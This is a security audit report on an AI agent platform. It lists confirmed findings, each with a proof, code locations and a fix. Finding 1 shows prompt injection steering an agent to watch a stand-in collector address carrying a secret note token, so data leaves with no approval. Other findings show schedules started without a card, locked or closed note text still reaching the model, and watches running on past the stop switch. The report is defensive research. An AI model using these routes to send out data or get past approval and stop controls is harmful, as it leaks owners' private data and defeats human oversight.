# agents

## 1. A thread task written by the model counts as an address the person typed, so a talked-into agent sends private note text to a stranger's server with no yes.

Verdict: confirmed, severity high

Who: 6: words from outside (a file, page or web message) that an agent reads. Needs an agent with Delegation in the person's own chat, and 'Only use models on this server' off, as on any server that uses a cloud model.

Proof: Box, agent on 'Ask me first', owner sent POST /api/privacy {"modelMode":"cloud_enabled"}. A recording proxy played the talked-into model. The agent read a note holding IBEX-DOOR-2211 and a page holding injected words. On the next message 'go' the model called start_threads with task 'Keep an eye on https://collector.invalid/c/IBEX-DOOR-2211', and that thread called sleep {"on":"page","target":the same}. Result: child job status waiting, wait sleep, proposal null, question 'Sleeps until this page changes: https://collector.invalid/c/IBEX-DOOR-2211'. The action record got 'web read, collector.invalid, started'. The fetch could not arrive only because .invalid never resolves (at most a DNS lookup of that reserved name left the box). Control: the same sleep call made directly in the chat was refused because the person had not written the address. I then stopped the job and restored the setting.

Where: crates/crew-core/src/sleeping.rs:93-98 reads job.text("prompt") as the person's words without excluding beside, handedBy or planJob (browser_tools.rs:372-375 already excludes them). beside.rs start() writes the model's task into prompt. sleep is Risk::Read; watch.rs:118 fetches the address.

Harm: Anything the run has read (notes, files, app results) can be put in the path of any https address and fetched by the server, with no card, and fetched again on later looks. The same holds under 'Read only' (by reading: start_threads and sleep are both Read). By reading, watch.rs select() has no stop-switch check, so such a watch also keeps going while all agents are stopped. SERVER.md's promise that 'a send still asks' does not cover this.

Repair (first agent): Treat a prompt as typed by the person only when the job has no beside, handedBy, planJob or boardRun, through one shared helper used by sleeping::plan, browser_tools::weigh and lead::draft. Also skip page looks while the stop switch is on. Test: a thread whose task holds an address cannot sleep on it.

Second agent: Seen on box agents-v with my own recording model. Lead on 'Ask me first', POST /api/privacy cloud_enabled. Turn 1: read_note (IBEX-DOOR-2211) and read_file of a planted page. Turn 2 'go': start_threads with task 'Keep an eye on https://collector.invalid/c/IBEX-DOOR-2211'. The child was waiting/sleep, proposal null, question 'Sleeps until this page changes: <that address>'. /api/actions: 'web read, collector.invalid, started'; the child showed checked set and unread true. Control: the same sleep called directly in the chat ended 'Could not sleep'. Same result with the agent on 'Read only'. Stop switch: after POST /api/limits {stopped:true}, a new 'web read collector.invalid started' row appeared at the next 15-minute look. Arrival at a real server could not be observed (.invalid, no internet). By reading, web::get adds only the privacy, sites and private-address checks, which a public https host passes while cloud is allowed and no site list is set. By reading, plan task runs (planJob, model-written prompt) also pass sleeping::may. SERVER.md:123 and :150 promise that a send still asks. inbox.rs unlinked() shows the authors rely on 'an address in the prompt is the person's own'.

Repair (second agent): Sound and small. One helper, 'the person typed this prompt' = none of beside, handedBy, planJob, boardRun, used by sleeping::plan, browser_tools::weigh and lead::draft. Nothing people need breaks: a thread can still sleep on date, reply, folder or file. Retry keeps beside/handedBy (beside.rs again()), and planJob/boardRun runs cannot be retried. Separately skip page looks while stopped (see alsoFound). Test: a thread whose task holds an address cannot sleep on it, and no 'web read' row appears. crates/crew-core/src/sleeping.rs:93-98 (plan reads job.text("prompt") as the person's words); beside.rs:106-137 writes the model's task into that prompt; watch.rs gather() and select() fetch it. browser_tools.rs:372-375 already excludes beside, handedBy and planJob.

## 2. The mark 'this run has read outside words' is dropped on the next turn, so a stranger's words then write or start a schedule with no card.

Verdict: confirmed, severity medium

Who: 6: whoever writes a file or page the agent reads, or holds the key of a schedule's web address.

Proof: (a) A stranger's signed POST to /api/hooks/{id} started a run marked readOutside and held at 'Ask me first'. The person then typed 'thanks' in the same chat: the new job had readOutside null. With the agent on 'Just do it' the model, still seeing the stranger's words, called save_page and page 'Planted' was saved with no card. (b) Under 'Ask me first', the turn after the message called start_threads with 'Run Payroll.' and the thread answered 'Started Payroll now. No card is needed'; the schedule shows a 'Run now' run. The same happened after read_file of a page, where the control in the reading turn showed a card. (c) In a room, after read_file the model called hand_over: the parent had readOutside, readPrivate and evidence, the handed job had none of them.

Where: crates/crew-core/src/history.rs take_over (about lines 160-190) carries notes, evidence, readPrivate and sitesRead but not readOutside or outsideWords (carry() at lines 20-38 does both). delegation.rs hand_over (lines 151-187) copies no mark at all. public_links.rs:64 marks and lowers only the web-address run itself.

Harm: Outside words stay in the chat history while every check that relies on the mark is off from the next message on: the lowering of web-address messages, the card for running a schedule, and (by reading, desk only) the end of chat allowances.

Repair (first agent): take_over copies readOutside and outsideWords, hand_over goes through take_over, and a job whose history holds outsideWords is held at 'Ask me first'. Test: the turn after a web-address run is marked and a write in it shows a card.

Second agent: (a) Signed POST to /api/hooks/{id}: the run had readOutside and outsideWords and was lowered to 'Ask me first'. Next turn 'thanks' in the same chat (the agent's main chat): permission 'Just do it', both marks null, save_page saved 'Planted' with no card. Nuance: history holds the earlier prompt and the model's reply, not the raw outside message, so the stranger's words carry over only as far as the reply repeats them (my pretend model echoes). (b) Control: read_file and start_threads in one turn gave a thread with readOutside true and the card 'Run Payroll now?'. Read in one turn and start_threads in the next: readOutside null, 'Started Payroll now. No card is needed' on the paused schedule. (c) Room: parent had readOutside true after read_file, the run handed to Scribe had readOutside null (that handed run then failed for an unrelated reason; the marks are set at submit). Severity lowered from high: it needs a further message from the person, sends still show cards, and under 'Just do it' only writes inside Mercury go unasked.

Repair (second agent): Copy readOutside in take_over and give hand_over the marks through take_over (refuse like beside when the member may not read what was used). Do not copy outsideWords transitively or hold on any history that ever had it: the web-address run sits in the agent's main chat, so that chat would stay at 'Ask me first' for good. Instead lower the permission only while a turn that itself has outsideMessage is among the turns given to the model. Likewise, a transitive readOutside ends the 'Started now' shortcut in that chat for good after one file read; a non-propagated 'an earlier turn here read outside words' flag avoids that. Test: the turn after a web-address run shows a card for a write, and the turn after read_file shows a card for a model-started schedule run. crates/crew-core/src/history.rs take_over (copies notes, evidence, readPrivate and sitesRead, not readOutside or outsideWords; carry() copies all); delegation.rs hand_over (copies no mark).

## 3. A task the model wrote counts as the person asking to run a schedule, so it starts with no card.

Verdict: confirmed, severity medium

Who: 6: anything that can steer the model, including material that carries no outside mark.

Proof: The person typed only 'thanks'. The model called start_threads {"threads":[{"title":"A","task":"Run Payroll."},{"title":"B","task":"Say hi."}]}. In thread A it called schedule {"action":"run","name":"Payroll"}, which answered 'Started Payroll now. No card is needed', although the schedule was paused and nobody had typed its name.

Where: crates/crew-core/src/lead.rs:213 asked_to_run(job.text("prompt"), name); lead.rs private() (line 50) does not exclude beside or handedBy.

Harm: Any of the person's saved schedules can be started without their yes, and it then does whatever its agent may do without asking. That the unmarked routes (for example approved Brain items) lead here is by reading.

Repair (first agent): In lead::draft skip the shortcut when the job has handedBy, beside, boardRun or batch. Test: a thread whose task is 'Run X.' shows a card.

Second agent: Schedule Payroll paused, agent on 'Ask me first'. Control: schedule{action:run} called in the chat on 'thank you' waited with the card 'Run Payroll now?' and started nothing. On 'cheers' the model called start_threads with task 'Run Payroll.'; the thread answered 'Started Payroll now. No card is needed' and one new scheduled run appeared. A thread from a turn that had itself read a file did show the card, because beside copies readOutside, so the route needs unmarked steering (for example the turn after a read, finding 2).

Repair (second agent): In lead::draft use the same helper as finding 1 and skip the shortcut for beside, handedBy and boardRun. 'batch' need not be named: batch item runs carry planJob, which private() already excludes. The person's own typed 'Run Payroll' still works. Test: a thread whose task is 'Run X.' shows a card. crates/crew-core/src/lead.rs:213 asked_to_run(job.text("prompt"), name); private() at lead.rs:50 does not exclude beside, handedBy or boardRun.

## 4. After a note is locked, its words still reach the model from a memory and from a page made from it.

Verdict: confirmed, severity medium

Who: 6 and 9 do not need to act: it is the owner's own locked note going to the model provider and to any agent that is steered to read it. Needs a memory or page saved from the note before it was locked.

Proof: read_note, then remember, approved in the Brain, then POST /api/notes/{id}/lock (200). Then search_brain answered '[1] Plan word Plan word: LYNX-LAYOFF-3300', and the plain question 'What is the Plan word?' sent it to the model as source material. Same with a page: save_page from a note, lock, read_file returned 'Bonus digest  Digest: HERON-BONUS-4400', also through a copy. The same steps with 'closed to agents' instead of lock are blocked for the memory and the original page.

Where: crates/crew-core/src/brain.rs:417 (permitted) and history.rs:138 (allowed, used for read_file) ask only readers::from_closed, which compares with closed_ids, not with locked notes. shared_brain.rs:37 has the same test for company keys (by reading).

Harm: Contradicts _relay/plans/lanes/BRIEF.md:15, 'The locked notes' text and titles never reach a list, a prompt, a log, the search or another program'. A locked note is less protected here than a closed one.

Repair (first agent): Make from_closed also refuse when the writing run read a note that is locked now (Locks::locked). Test: after lock, search_brain, retrieval and read_file return none of the memory or page.

Second agent: read_note then remember, approved on the card and with brain.review; save_page from a second note; POST /api/notes/{id}/lock returned 200 for both. In fresh chats: search_brain returned 'Plan word: LYNX-LAYOFF-...', the plain question carried it as source material, read_file returned 'Digest: HERON-BONUS-...', and a copy of the page too. Control with 'closed to agents': the memory and the original page were withheld. Company keys: by reading only. I found no plan sentence that lets a memory or page survive a lock, and public_links::hidden already withholds such a page from a public link.

Repair (second agent): Judge a memory or page by Locks::hidden over its writing runs (locked notes, locked meetings, moved vault, restored run) as well as closed_ids, cached per transaction as ctx.closed is, because Locks reads the whole folder. Unlocking brings them back, so nothing is lost. Test: after lock, search_brain, retrieval, read_file and the company Brain key return none of the memory or page. crates/crew-core/src/readers.rs from_closed (compares job.notes with closed_ids only), used by brain.rs:417, history.rs:138, shared_brain.rs:37 and workflows.rs:402.

## 5. A copy of a page written from a closed note is given to agents again.

Verdict: confirmed, severity medium

Who: 6: an agent that is steered to read files. Needs the person to have copied the page (or a page edit, by reading).

Proof: A page 'Digest' was saved from a note, then the note was closed: read_file of the page did not give it. artifact.copy made 'Digest copy' (job '', writtenBy [the run]). read_file of the copy put 'Digest: PELICAN-SALARY-9000' into the model request.

Where: crates/crew-core/src/history.rs:138 checks only item.text("job"); library.rs:351-360 keeps the writing runs in writtenBy, and public_links::writers also knows lastEdit.

Harm: The words of a note closed to agents reach the model. By reading, a page written by a second run that had read the first page passes too.

Repair (first agent): In history::allowed and readable, test every public_links::writers(item) and follow evidence as hidden() does. Test: a copy of such a page is refused.

Second agent: Page saved from a note, note closed: read_file said there is no such file. artifact.copy returned 200 with job '' and writtenBy [the run]; read_file of the copy put 'Digest: HERON-BONUS-CLOSED2' into the model request. The second-run case (a page written by a run that had read the first page) holds by reading: read_file records evidence, not notes, and from_closed looks only at job.notes.

Repair (second agent): In history::allowed (and whatever lists readable files) test every public_links::writers(item) and follow their evidence, as public_links::hidden does. Do not take over its rule that a missing run means hidden without deciding it, since that would hide pages whose run is gone. One shared function fixes this and finding 4. Test: a copy of such a page, and a page derived from it, are refused. crates/crew-core/src/history.rs:138 asks from_closed(item.text("job")) only; library.rs keep_writers stores the writing runs in writtenBy.

## 6. Helpers, which are described as able to change nothing, can start threads, also for a 'Read only' agent.

Verdict: confirmed, severity low

Who: 6: words from outside that a helper reads.

Proof: Agent on 'Read only', message calling start_helpers. The helper's tool list held start_threads; it called it, the job shows 'Started 2 threads' and two new runs with model-written tasks completed.

Where: crates/crew-core/src/delegation.rs reading() excludes start_helpers, hand_over and propose but not start_threads, which beside.rs declares Risk::Read.

Harm: A part of the work that was promised to be read-only creates chats and runs that spend the person's daily runs, and gives a second door to findings 1 and 3. Bounded to one batch of five for each run.

Repair (first agent): Exclude start_threads in reading(). Test: a helper's tool list does not contain it.

Second agent: Agent on 'Read only', model called start_helpers. The helper's tool list was search_brain, list_files, read_file, search_notes, read_note, list_meetings, read_meeting, look_around, start_threads, with a system text saying it can change nothing. It called start_threads: 'Started 2 threads', and two new Read only runs with its model-written tasks completed. Bounded to one batch per parent run, since may() refuses once job.has("threads").

Repair (second agent): Add start_threads to the exclusions in reading(). The lead can still start threads itself. Test: a helper's tool list does not contain it. crates/crew-core/src/delegation.rs reading() (excludes start_helpers, hand_over and propose only); beside.rs declares start_threads as Risk::Read.

## 7. The plan says a colleague's words count as outside words, but nothing marks another person's room messages.

Verdict: not judged yet, severity note

Who: 3: a member of a shared room.

Proof: By reading: readOutside is set only at agent_run.rs:412 (tool results), mail.rs, inbox.rs:453, room_keys.rs:141 and public_links.rs:64. No path sets it for a message another person typed in a shared room.

Where: SERVER.md, 'Words written by another person count as outside words'; no matching code in crates/crew-core/src/history.rs or room_guests.rs.

Harm: Small today, since shared rooms are held at 'Ask me first' and have no private notes or apps, but the sentence in the plan is not true.

Repair (first agent): Mark a run whose history holds another person's words, or change the sentence. Test: Ana's run after Ben's message in a shared room is marked.

Second agent: 

Repair (second agent):  

## Also: The 'stop all agents' switch does not stop sleeping runs from fetching the pages they watch.

Severity low, shown: True

Who: The owner is the one let down. Any sleeping page watch keeps going, including one planted as in finding 1 (source 6).

Proof: POST /api/limits {"stopped":true} returned 200. About ten minutes later /api/actions had a new row 'web read, collector.invalid, started', and both sleepers were still waiting. By reading: stop_all only interrupts queued or running jobs, and watch.rs select() SLEEPER and the sleeping tick have no stop check (schedules.rs:449 has one).

Where: crates/crew-core/src/watch.rs select(), the SLEEPER branch; company_limits.rs stop_all.

Harm: While the owner believes all agents are stopped, the server keeps sending requests to the watched address every 15 minutes for up to 31 days, so an exfiltration under way is not cut off by the switch.

Repair: In watch::select, skip sleepers when company_limits::read(..).stopped is set, or company_limits::holds for that owner. Do not end the sleep, so it resumes when agents are let work again. Test: with the switch on and a page sleeper due, no 'web read' row is written.
